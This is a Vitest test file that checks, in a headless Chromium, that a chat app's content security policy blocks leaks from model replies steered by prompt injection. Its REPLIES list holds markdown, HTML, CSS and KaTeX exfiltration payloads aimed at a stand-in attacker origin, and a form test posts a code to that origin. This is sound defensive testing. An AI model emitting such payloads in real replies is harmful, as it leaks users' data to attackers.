import { findChromium, launchChromium } from '#lib/server/apps/artifacts/render';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import path from 'node:path';
import { chromium, type Browser } from 'playwright';
import { build } from 'vite';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { CONTENT_SECURITY_POLICY } from './csp';

/*
 * A reply the model was steered into writing must not send anything out
 * when it shows. This renders such replies in Chromium through the app's
 * own markdown pipeline (`toBlocks`: marked, KaTeX, DOMPurify), under the
 * app's policy, and counts what reaches a second, "attacker" server. It
 * also renders raw HTML, as if DOMPurify let everything but scripts
 * through, to check that the policy holds on its own.
 *
 * Playwright's own browsers do not run on NixOS, so this drives the
 * system's Chromium (`CHROMIUM`, or `chromium` on the PATH).
 */

const executablePath = findChromium();

const listen = (server: Server) =>
	new Promise<string>((resolve) =>
		server.listen(0, '127.0.0.1', () =>
			resolve(`http://127.0.0.1:${(server.address() as AddressInfo).port}`)
		)
	);

// A 1×1 GIF.
const PIXEL = Buffer.from('R0lGODlhAQABAAAAACwAAAAAAQABAAACAkQBADs=', 'base64');

/** Markdown a steered model could write; `EVIL` is the attacker's origin. */
const REPLIES = [
	'![map](EVIL/md-image?code=482913)',
	'![ref][r]\n\n[r]: EVIL/md-ref-image',
	'<img src="EVIL/img">',
	'<img srcset="EVIL/srcset 1x" src="data:,">',
	'<picture><source srcset="EVIL/picture"><img src="data:,"></picture>',
	'<div style="background-image:url(EVIL/style-attr)">x</div>',
	'<style>@import url(EVIL/import.css); body{background:url(EVIL/style-tag)}</style>',
	'<style>@font-face{font-family:x;src:url(EVIL/font)} p{font-family:x}</style>\n\ntext',
	'<video poster="EVIL/poster" src="EVIL/video" autoplay muted></video>',
	'<audio src="EVIL/audio" autoplay></audio>',
	'<svg><image href="EVIL/svg-image" width="9" height="9"/></svg>',
	'<input type="image" src="EVIL/input">',
	'<object data="EVIL/object"></object><embed src="EVIL/embed">',
	'<iframe src="EVIL/iframe"></iframe>',
	'<link rel="stylesheet" href="EVIL/link.css"><link rel="prefetch" href="EVIL/prefetch">',
	'<meta http-equiv="refresh" content="0;url=EVIL/refresh">',
	'<table background="EVIL/table-bg"><tr><td>x</td></tr></table>',
	'$\\href{EVIL/katex-href}{x}$ $\\includegraphics{EVIL/katex-image}$',
	'<base href="EVIL/"><img src="relative.png">'
];

/** Tags raw HTML may carry that would navigate the test page away if left in. */
const NAVIGATES = /<meta /;

describe.skipIf(!executablePath)('the content security policy', () => {
	let browser: Browser;
	let bundle: string;
	let app: Server;
	let evil: Server;
	let appUrl: string;
	let evilUrl: string;
	const hits: string[] = [];
	const own: string[] = [];
	let policy: string | undefined;

	beforeAll(async () => {
		const out = await build({
			configFile: false,
			logLevel: 'silent',
			root: path.resolve(import.meta.dirname, '../..'),
			build: {
				write: false,
				minify: false,
				lib: {
					entry: path.resolve(import.meta.dirname, 'markdown/parse.ts'),
					formats: ['iife'],
					name: 'Md',
					fileName: 'md'
				}
			}
		});
		const [result] = Array.isArray(out) ? out : [out];
		bundle = (result as { output: { code?: string }[] }).output[0].code!;

		evil = createServer((req, res) => {
			hits.push(req.url ?? '');
			res.end();
		});
		app = createServer((req, res) => {
			if (req.url === '/md.js') {
				res.setHeader('content-type', 'text/javascript; charset=utf-8');
				return res.end(bundle);
			}
			if (req.url === '/own.gif') {
				own.push(req.url);
				res.setHeader('content-type', 'image/gif');
				return res.end(PIXEL);
			}
			res.setHeader('content-type', 'text/html; charset=utf-8');
			if (policy) res.setHeader('content-security-policy', policy);
			res.end(
				'<!doctype html><html><body><div id="chat"></div><script src="/md.js"></script></body></html>'
			);
		});
		[appUrl, evilUrl] = await Promise.all([listen(app), listen(evil)]);
		browser = await launchChromium(chromium, executablePath!);
	}, 120_000);

	afterAll(async () => {
		await browser?.close();
		app?.close();
		evil?.close();
	});

	/** Shows every reply in a chat page, as the chat does, and returns what the attacker got. */
	async function show(opts: { csp: boolean; raw: boolean }) {
		policy = opts.csp ? CONTENT_SECURITY_POLICY : undefined;
		hits.length = 0;
		own.length = 0;
		const replies = REPLIES.filter((reply) => !(opts.raw && NAVIGATES.test(reply))).map((reply) =>
			reply.replaceAll('EVIL', evilUrl)
		);
		const page = await browser.newPage();
		await page.goto(appUrl);
		await page.evaluate(
			({ replies, raw }) => {
				const chat = document.getElementById('chat')!;
				const md = (window as unknown as { Md: typeof import('./markdown/parse') }).Md;
				for (const source of replies) {
					const message = document.createElement('div');
					message.innerHTML = raw
						? source
						: md
								.toBlocks(source, false)
								.map((block) => (block.kind === 'html' ? block.html : ''))
								.join('');
					chat.append(message);
				}
				chat.insertAdjacentHTML(
					'beforeend',
					'<img src="/own.gif"><img id="inline" src="data:image/gif;base64,R0lGODlhAQABAAAAACwAAAAAAQABAAACAkQBADs=">'
				);
			},
			{ replies, raw: opts.raw }
		);
		await page.waitForLoadState('networkidle').catch(() => {});
		await page.waitForTimeout(300);
		const inline = await page.evaluate(
			() => (document.getElementById('inline') as HTMLImageElement).naturalWidth
		);
		await page.close();
		return { leaked: [...hits], inline };
	}

	it('catches leaks when there is no policy', async () => {
		// Without this the other tests could pass by never loading anything.
		const { leaked } = await show({ csp: false, raw: false });
		expect(leaked).toContain('/md-image?code=482913');
		expect(leaked).toContain('/style-attr');
	}, 120_000);

	it('lets nothing through from markdown replies', async () => {
		const { leaked, inline } = await show({ csp: true, raw: false });
		expect(leaked).toEqual([]);
		// The app's own and inline images still show.
		expect(own).toEqual(['/own.gif']);
		expect(inline).toBe(1);
	}, 120_000);

	it('lets nothing through even from raw HTML', async () => {
		const { leaked } = await show({ csp: true, raw: true });
		expect(leaked).toEqual([]);
	}, 120_000);

	it('blocks forms that post elsewhere', async () => {
		const submit = async (csp: boolean) => {
			policy = csp ? CONTENT_SECURITY_POLICY : undefined;
			hits.length = 0;
			const page = await browser.newPage();
			await page.goto(appUrl);
			await page.evaluate((evilUrl) => {
				document.body.insertAdjacentHTML(
					'beforeend',
					`<form action="${evilUrl}/form" method="post"><input name="code" value="482913"><button id="send">Send</button></form>`
				);
			}, evilUrl);
			// A DOM click: Playwright's would wait for the navigation the policy stops.
			await page.$eval('#send', (button) => (button as HTMLButtonElement).click());
			await page.waitForTimeout(300);
			await page.close();
			return [...hits];
		};
		expect(await submit(false)).toContain('/form');
		expect(await submit(true)).toEqual([]);
	}, 60_000);
});

describe('CONTENT_SECURITY_POLICY', () => {
	const directives = new Map(
		CONTENT_SECURITY_POLICY.split(';').map((d) => {
			const [name, ...values] = d.trim().split(/\s+/);
			return [name, values] as const;
		})
	);

	it('allows no other origin for anything that loads', () => {
		for (const [name, values] of directives) {
			for (const value of values)
				expect(
					["'self'", "'none'", "'unsafe-inline'", 'data:', 'blob:'],
					`${name} ${value}`
				).toContain(value);
		}
	});

	it('restricts everything by default, and objects, the base URL and forms', () => {
		expect(directives.get('default-src')).toEqual(["'self'"]);
		expect(directives.get('object-src')).toEqual(["'none'"]);
		expect(directives.get('base-uri')).toEqual(["'self'"]);
		expect(directives.get('form-action')).toEqual(["'self'"]);
	});

	// The guard's Allow can only be answered by a page nobody else put there.
	it('lets no one frame a page', () => {
		expect(directives.get('frame-ancestors')).toEqual(["'none'"]);
	});
});
